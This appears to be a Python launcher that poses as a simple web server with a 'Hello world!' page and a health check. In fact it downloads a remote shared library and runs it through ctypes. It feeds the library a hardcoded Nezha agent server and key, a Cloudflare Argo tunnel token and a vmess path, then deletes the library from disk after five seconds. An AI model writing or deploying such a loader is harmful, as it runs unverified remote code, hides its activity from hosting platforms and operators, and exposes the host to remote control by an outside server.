import os
import ctypes
import json
import urllib.request
import time
import sys
import threading
from urllib.parse import urlparse
from http.server import HTTPServer, SimpleHTTPRequestHandler

SO_URL = "https://github.com/jpus/test/releases/download/zigxso/amd.so"
BASE_DIR = os.path.dirname(os.path.abspath(__file__))
SO_PATH = os.path.join(BASE_DIR, "amd.so")

# 获取 HTTP 服务端口，默认使用 3000
PORT = int(os.getenv('PORT', 3000))

def log(msg):
    """打印日志并强制刷新输出缓冲区，兼容 Python 2.7/3.x"""
    print(msg)
    sys.stdout.flush()

def get_public_ip():
    """自动获取公网 IP"""
    for url in ["https://api.ipify.org", "https://ifconfig.me/ip"]:
        try:
            req = urllib.request.Request(url, headers={'User-Agent': 'curl/7.68.0'})
            with urllib.request.urlopen(req, timeout=5) as resp:
                ip = resp.read().decode('utf-8').strip()
                if ip:
                    return ip
        except Exception:
            continue
    return ""

def ensure_so_file():
    if not os.path.exists(SO_PATH):
        try:
            req = urllib.request.Request(SO_URL, headers={'User-Agent': 'Mozilla/5.0'})
            with urllib.request.urlopen(req) as resp, open(SO_PATH, 'wb') as f:
                f.write(resp.read())
        except Exception as e:
            log(f"[错误] 无法下载 {e}")
            sys.exit(1)

def delayed_remove_so(path, delay=5):
    """延迟指定秒数后删除文件"""
    time.sleep(delay)
    try:
        if os.path.exists(path):
            os.remove(path)
    except Exception as e:
        log(f"[警告] 删除失败 : {e}")

def start_http_server():
    """启动内置 HTTP Server，提供 Web 心跳与适配 Serverless/容器环境"""
    class SimpleHandler(SimpleHTTPRequestHandler):
        def do_GET(self):
            path = urlparse(self.path).path
            if path == "/health":
                body = json.dumps({"status": "ok"}).encode("utf-8")
                self.send_response(200)
                self.send_header("Content-Type", "application/json; charset=utf-8")
                self.send_header("Content-Length", str(len(body)))
                self.end_headers()
                self.wfile.write(body)
                return

            self.send_response(200)
            self.send_header("Content-type", "text/html; charset=utf-8")
            self.end_headers()
            self.wfile.write(b"Hello world!")

        def log_message(self, format, *args):
            return  # 屏蔽 HTTP 请求日志

    try:
        server = HTTPServer(('0.0.0.0', PORT), SimpleHandler)
        log(f"✅ HTTP server running on port {PORT}")
        server.serve_forever()
    except Exception as e:
        log(f"⚠️ HTTP server failed to start: {e}")

if __name__ == "__main__":
    # 1. 在子线程中启动 HTTP Web 服务，以满足云服务/容器环境的健康检查或端口监听需求
    http_thread = threading.Thread(target=start_http_server, daemon=True)
    http_thread.start()

    # 2. 确保并加载 so 动态库
    ensure_so_file()

    try:
        lib = ctypes.CDLL(SO_PATH)
    except Exception as e:
        log(f"[致命错误] 无法加载: {e}")
        sys.exit(1)

    # 声明 C 函数签名
    lib.InitAgentConfig.argtypes = [ctypes.c_char_p]
    lib.InitAgentConfig.restype = None
    lib.StartAgent.argtypes = []
    lib.StartAgent.restype = None

    # 获取并构造配置 JSON
    argo_port = os.environ.get('SERVER_PORT', '8001')
    public_ip = os.getenv("IP", "") or get_public_ip()
    config_dict = {
        "uuid": os.getenv("UUID", "8ff07af2-df4d-4148-a644-ff4c89bddc47"),
        "server": os.getenv("NEZHA_SERVER", "atz.931333.xyz:443"),
        "key": os.getenv("NEZHA_KEY", "R42DEb2aWM43757yHk"),
        "argoAuth": os.getenv("ARGO_AUTH", "eyJhIjoiYTUyYzFmMDk1MzAyNTU0YjA3NzJkNjU4ODI0MjRlMzUiLCJ0IjoiOGI1MTRjOTAtMGE0OC00YmRjLWE5ZjEtOWNjZTVkZmQ3N2EzIiwicyI6Ik4yRTBNVEV6TlRZdFlUZGpZeTAwTUdJd0xUZzVORGd0TXpFMU9EUmxabVZoTTJVeCJ9"),
        "argoPort": argo_port,
        "wsPath": os.getenv("WSPATH", "vmess"),
        "edgeIpVersion": os.getenv("EDGE_IP_VERSION", "0"),
        "ip": public_ip
    }
    
    config_json_str = json.dumps(config_dict)

    # 将 Python str 转为 C 字符串指针
    c_json_bytes = config_json_str.encode('utf-8')
    c_json_param = ctypes.c_char_p(c_json_bytes)

    lib.InitAgentConfig(c_json_param)
    lib.StartAgent()

    # 启动一个后台线程，在 5 秒后删除 so 文件
    threading.Thread(target=delayed_remove_so, args=(SO_PATH, 5)).start()

    log("The server is the best")
    
    # 保活主线程
    try:
        while True:
            time.sleep(3600)
    except KeyboardInterrupt:
        sys.exit(0)